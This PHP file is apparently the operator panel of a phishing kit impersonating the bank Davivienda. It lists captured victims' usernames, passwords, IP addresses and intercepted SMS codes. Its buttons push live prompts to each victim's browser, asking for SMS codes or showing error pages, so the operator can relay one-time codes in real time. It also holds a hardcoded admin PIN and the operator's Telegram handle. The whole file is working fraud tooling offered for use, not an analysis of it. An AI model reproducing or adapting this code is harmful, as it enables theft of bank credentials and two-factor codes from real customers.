<?php
session_start();
// ================= CONFIGURACIÓN =================
$password_admin = "IMPALASS"; 
$telegram_user  = "Dirtyo25"; 
$logo_url       = "https://1000logos.net/wp-content/uploads/2020/10/Davivienda-Logo.png"; 
// =================================================

// --- 1. API DE ESCUCHA ---
if (isset($_GET['check'])) {
    header('Content-Type: application/json');
    $ip = $_SERVER['REMOTE_ADDR'];
    $uid = str_replace([':', '.'], '_', $ip);
    $file = "status_$uid.json";
    if (file_exists($file)) {
        echo file_get_contents($file);
        $data = json_decode(file_get_contents($file), true);
        if (isset($data['action']) && ($data['action'] == "error" || $data['action'] == "error_otp")) {
            unlink($file); 
        }
    } else {
        echo json_encode(["action" => "waiting"]);
    }
    exit;
}

// --- 2. SEGURIDAD ---
if (isset($_POST['login_pass']) && $_POST['login_pass'] === $password_admin) $_SESSION['admin_auth'] = true;
if (!isset($_SESSION['admin_auth'])) {
    echo '<!DOCTYPE html><html lang="es"><head><meta charset="UTF-8"><title>SISTEMA BLOQUEADO</title><style>body{background:#050505;color:#ed1c24;display:flex;justify-content:center;align-items:center;height:100vh;margin:0;font-family:sans-serif;}form{background:#111;padding:50px;border-radius:20px;border:1px solid #222;text-align:center;box-shadow:0 0 30px rgba(237,28,36,0.1);}input{background:#000;border:1px solid #333;color:#fff;padding:15px;border-radius:10px;width:100%;margin-bottom:20px;text-align:center;font-size:20px;outline:none;}button{background:#ed1c24;color:#fff;border:none;padding:15px 30px;border-radius:10px;cursor:pointer;font-weight:bold;width:100%;letter-spacing:1px;}</style></head><body><form method="POST"><h2>PANEL DE CONTROL V11</h2><input type="password" name="login_pass" placeholder="PIN DE ACCESO" autofocus><button>DESBLOQUEAR</button></form></body></html>';
    exit;
}

// --- 3. ACCIÓN INDIVIDUAL (REDRECCIÓN PERSONALIZADA) ---
if (isset($_GET['id']) && isset($_GET['action'])) {
    $uid = $_GET['id'];
    $action = $_GET['action'];
    
    // Si la acción es un redirect personalizado
    if ($action == "redirect" && isset($_GET['url'])) {
        file_put_contents("status_$uid.json", json_encode(["action" => "redirect", "url" => $_GET['url']]));
    } else {
        file_put_contents("status_$uid.json", json_encode(["action" => $action]));
    }
    header("Location: panel.php");
    exit();
}

// --- 4. ELIMINAR INDIVIDUAL ---
if (isset($_GET['delete_id'])) {
    $uid = $_GET['delete_id'];
    $logs_content = file_exists('logs.txt') ? file('logs.txt') : [];
    $new_logs = [];
    foreach($logs_content as $line) {
        if(strpos($line, $uid) === false) { $new_logs[] = $line; }
    }
    file_put_contents('logs.txt', implode('', $new_logs));
    @unlink("status_$uid.json");
    @unlink("sms_$uid.txt");
    @unlink("temp_$uid.txt");
    header("Location: panel.php");
    exit();
}

// --- 5. ELIMINACIÓN MASIVA ---
if (isset($_GET['del'])) {
    foreach (glob("status_*.json") as $f) unlink($f);
    foreach (glob("sms_*.txt") as $f) unlink($f);
    foreach (glob("temp_*.txt") as $f) unlink($f);
    if(file_exists('logs.txt')) file_put_contents('logs.txt', '');
    header("Location: panel.php");
    exit();
}

$logs = file_exists('logs.txt') ? array_reverse(file('logs.txt')) : [];
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Dav-Command Center V11</title>
    <link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@500;700&family=Inter:wght@400;600;900&display=swap" rel="stylesheet">
    <style>
        :root { --bg:#020202; --card:#0a0a0a; --border:#1a1a1a; --accent:#ed1c24; --text:#fafafa; --muted:#555; --user:#00f2ff; --pass:#ffe600; --sms:#00ff88; }
        * { box-sizing: border-box; }
        body { background: var(--bg); color: var(--text); font-family: 'Inter', sans-serif; margin: 0; padding: 20px; }
        
        .header { display: flex; justify-content: space-between; align-items: center; padding: 15px 25px; background: var(--card); border: 1px solid var(--border); border-radius: 20px; margin-bottom: 30px; box-shadow: 0 4px 20px rgba(0,0,0,0.5); }
        .logo-box img { height: 32px; }
        .title-main { font-weight: 900; font-size: 14px; letter-spacing: 2px; color: var(--muted); }
        .title-main span { color: var(--accent); }

        .top-nav { display: flex; gap: 10px; }
        .btn-top { text-decoration: none; padding: 10px 18px; border-radius: 12px; font-size: 11px; font-weight: 800; transition: 0.3s; text-transform: uppercase; }
        .btn-tele { background: #0088cc; color: #fff; }
        .btn-del { background: rgba(237, 28, 36, 0.05); color: var(--accent); border: 1px solid rgba(237, 28, 36, 0.1); }

        .grid { display: grid; grid-template-columns: repeat(auto-fill, minmax(400px, 1fr)); gap: 20px; }
        
        .card { background: var(--card); border: 1px solid var(--border); border-radius: 24px; padding: 25px; position: relative; transition: 0.3s; }
        .card:hover { border-color: #333; transform: scale(1.01); }
        
        .meta { display: flex; justify-content: space-between; font-size: 10px; color: #444; margin-bottom: 15px; font-family: 'JetBrains Mono'; }
        
        .data-box { background: #000; border-radius: 15px; padding: 15px; margin-bottom: 15px; border: 1px solid #111; }
        .field { display: flex; justify-content: space-between; padding: 10px 0; cursor: pointer; border-bottom: 1px solid #0a0a0a; }
        .field:last-child { border: none; }
        .lbl { font-size: 9px; color: #333; font-weight: 900; }
        .val { font-family: 'JetBrains Mono'; font-size: 14px; font-weight: 700; }

        .sms-box { background: rgba(0, 255, 136, 0.02); border: 1px dashed rgba(0, 255, 136, 0.1); border-radius: 15px; padding: 18px; margin-bottom: 20px; text-align: center; }
        .sms-val { color: var(--sms); font-family: 'JetBrains Mono'; font-size: 26px; font-weight: 800; letter-spacing: 4px; text-shadow: 0 0 10px rgba(0,255,136,0.2); }

        .actions { display: grid; grid-template-columns: 1fr 1fr; gap: 10px; }
        .btn { border: none; padding: 12px; border-radius: 12px; color: #fff; font-size: 10px; font-weight: 800; text-align: center; text-decoration: none; text-transform: uppercase; cursor: pointer; }
        .b-otp { background: #2563eb; } .b-tok { background: #d97706; } .b-err { background: #991b1b; } 
        .b-redir { background: #059669; grid-column: span 2; margin-top: 5px; }
        
        .btn-individual-del { position: absolute; top: 20px; right: 20px; background: #111; border: none; color: #444; cursor: pointer; width: 25px; height: 25px; border-radius: 50%; font-size: 14px; }
        .btn-individual-del:hover { background: var(--accent); color: white; }

        #toast { visibility: hidden; min-width: 250px; background-color: var(--accent); color: #fff; text-align: center; border-radius: 12px; padding: 16px; position: fixed; z-index: 1000; bottom: 30px; right: 30px; font-weight: 800; box-shadow: 0 10px 40px rgba(0,0,0,0.8); }
        #toast.show { visibility: visible; animation: fadein 0.5s, fadeout 0.5s 2.5s; }
        @keyframes fadein { from { bottom: 0; opacity: 0; } to { bottom: 30px; opacity: 1; } }
        @keyframes fadeout { from { bottom: 30px; opacity: 1; } to { bottom: 0; opacity: 0; } }
    </style>
</head>
<body>

    <div id="toast">DATOS COPIADOS AL PORTAPAPELES</div>

    <div class="header">
        <div class="logo-box"><img src="<?php echo $logo_url; ?>" alt="Logo"></div>
        <div class="title-main">PANEL <span>PRO</span> @DIRTYO25 <- TLG</div>
        <div class="top-nav">
            <a href="https://t.me/<?php echo $telegram_user; ?>" target="_blank" class="btn-top btn-tele">TELEGRAM</a>
            <a href="?del=1" class="btn-top btn-del" onclick="return confirm('¿PURGAR SISTEMA? Se borrará todo.')">LIMPIAR TODO</a>
        </div>
    </div>

    <div class="grid" id="main-grid">
        <?php foreach($logs as $index => $log): 
            $d = explode(' | ', $log); if(count($d) < 5) continue;
            $fecha = $d[0]; $ip = $d[1]; $user = trim($d[2]); $pass = trim($d[3]); $uid = trim($d[4]);
            $st_file = "status_$uid.json";
            $st_data = file_exists($st_file) ? json_decode(file_get_contents($st_file), true) : ['action' => 'esperando'];
            $st = $st_data['action'];
            $sms_file = "sms_$uid.txt";
            $sms_code = file_exists($sms_file) ? file_get_contents($sms_file) : 'S/N';
        ?>
        <div class="card st-<?php echo strtolower($st); ?>">
            <button class="btn-individual-del" onclick="if(confirm('¿Eliminar víctima?')) window.location.href='?delete_id=<?php echo $uid; ?>'">×</button>
            <div class="meta">
                <span><?php echo $ip; ?></span>
                <span><?php echo $fecha; ?></span>
            </div>

            <div class="data-box">
                <div class="field" onclick="copy('<?php echo $user; ?>')">
                    <span class="lbl">USUARIO</span>
                    <span class="val" style="color:var(--user)"><?php echo $user; ?></span>
                </div>
                <div class="field" onclick="copy('<?php echo $pass; ?>')">
                    <span class="lbl">CONTRASEÑA</span>
                    <span class="val" style="color:var(--pass)"><?php echo $pass; ?></span>
                </div>
            </div>

            <div class="sms-box">
                <div class="lbl" style="margin-bottom: 5px; color: var(--sms)">SMS CAPTURADO</div>
                <div class="sms-val"><?php echo $sms_code; ?></div>
            </div>

            <div class="actions">
                <a href="?id=<?php echo $uid; ?>&action=2fa" class="btn b-otp">PEDIR SMS</a>
                <a href="?id=<?php echo $uid; ?>&action=token" class="btn b-tok">DATOS MALOS</a>
                <a href="?id=<?php echo $uid; ?>&action=error" class="btn b-err">INDEX</a>
                <a href="?id=<?php echo $uid; ?>&action=error_otp" class="btn b-err">ERROR SMS</a>
            </div>
        </div>
        <?php endforeach; ?>
    </div>

    <script>
        function copy(text) {
            navigator.clipboard.writeText(text);
            var x = document.getElementById("toast");
            x.className = "show";
            setTimeout(function(){ x.className = x.className.replace("show", ""); }, 3000);
        }

        function promptRedir(id) {
            let url = prompt("Escribe el nombre del archivo o URL (ej: final.html, https://google.com):", "final.html");
            if (url) {
                window.location.href = `?id=${id}&action=redirect&url=${url}`;
            }
        }

        // Refresco inteligente sin parpadeo
        setInterval(() => {
            fetch(window.location.href)
            .then(response => response.text())
            .then(html => {
                const parser = new DOMParser();
                const doc = parser.parseFromString(html, 'text/html');
                const newGrid = doc.getElementById('main-grid').innerHTML;
                if(document.getElementById('main-grid').innerHTML !== newGrid) {
                    document.getElementById('main-grid').innerHTML = newGrid;
                }
            });
        }, 4000);
    </script>
</body>
</html>